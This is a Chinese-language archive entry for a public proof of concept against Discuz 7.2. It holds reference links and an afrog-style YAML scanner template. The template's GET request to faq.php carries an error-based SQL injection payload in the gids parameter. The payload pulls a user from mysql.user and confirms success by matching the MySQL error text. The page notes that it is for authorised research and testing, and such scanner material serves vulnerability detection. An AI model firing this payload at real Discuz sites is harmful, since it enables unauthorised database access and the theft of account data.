---
title: 'discuz-v72-sqli: Discuz V72 sqli'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Discuz V72
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/discuz-v72-sqli.yaml
biupoc_url: https://poc.biu.life/ti/r7G0hlftskkVKuQrt8ON66wFO5Ed4pCWtm_1LUBJqCcdhlLQVCS9wKrJCzh65cm8XCc
references:
- https://github.com/emadshanab/goby_poc5/blob/main/Discuz_v72_SQLI.json
- https://neptliang.github.io/2020/12/24/Xray-POC/
- https://github.com/chaitin/xray/blob/master/pocs/discuz-v72-sqli.yml
- https://github.com/v998/discuz
- https://www.cnblogs.com/LittleHann/p/4524773.html
- https://yaklang.com/Yaklab/wiki/DetectionPlug-in/Discuz/
- https://github.com/alpha1e0/pentestdb/blob/master/exploit/cms_discuz_7_2_sortid_sql_injection.py
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://vulners.com/myhack58/MYHACK58:62201450898
---

# discuz-v72-sqli: Discuz V72 sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/r7G0hlftskkVKuQrt8ON66wFO5Ed4pCWtm_1LUBJqCcdhlLQVCS9wKrJCzh65cm8XCc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Discuz V72
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Discuz V72 sqli

## PoC

```yaml
id: discuz-v72-sqli

info:
  name: Discuz V72 sqli
  author: leezp
  severity: high
  description: |-
    Discuz V72 sqli
  tags: discuz,sqli
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /faq.php?action=grouppermission&gids[99]=%27&gids[100][0]=)%20and%20(select%201%20from%20(select%20count(*),concat((select%20concat(user,0x3a,md5(1234),0x3a)%20from%20mysql.user%20limit%200,1),floor(rand(0)*2))x%20from%20information_schema.tables%20group%20by%20x)a)%23
    expression: 'response.status == 200 && response.body.bcontains(b"81dc9bdb52d04dc20036dbd8313ed055") && response.body.bcontains(b"Discuz! info</b>: MySQL Query Error")'
expression: r0()
```

独立文件：[`pocs/2025/2025_discuz-v72-sqli-discuz-v72-sqli.yaml`](../../pocs/2025/2025_discuz-v72-sqli-discuz-v72-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/discuz-v72-sqli.yaml
- https://github.com/emadshanab/goby_poc5/blob/main/Discuz_v72_SQLI.json
- https://neptliang.github.io/2020/12/24/Xray-POC/
- https://github.com/chaitin/xray/blob/master/pocs/discuz-v72-sqli.yml
- https://github.com/v998/discuz
- https://www.cnblogs.com/LittleHann/p/4524773.html
- https://yaklang.com/Yaklab/wiki/DetectionPlug-in/Discuz/
- https://github.com/alpha1e0/pentestdb/blob/master/exploit/cms_discuz_7_2_sortid_sql_injection.py
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://vulners.com/myhack58/MYHACK58:62201450898
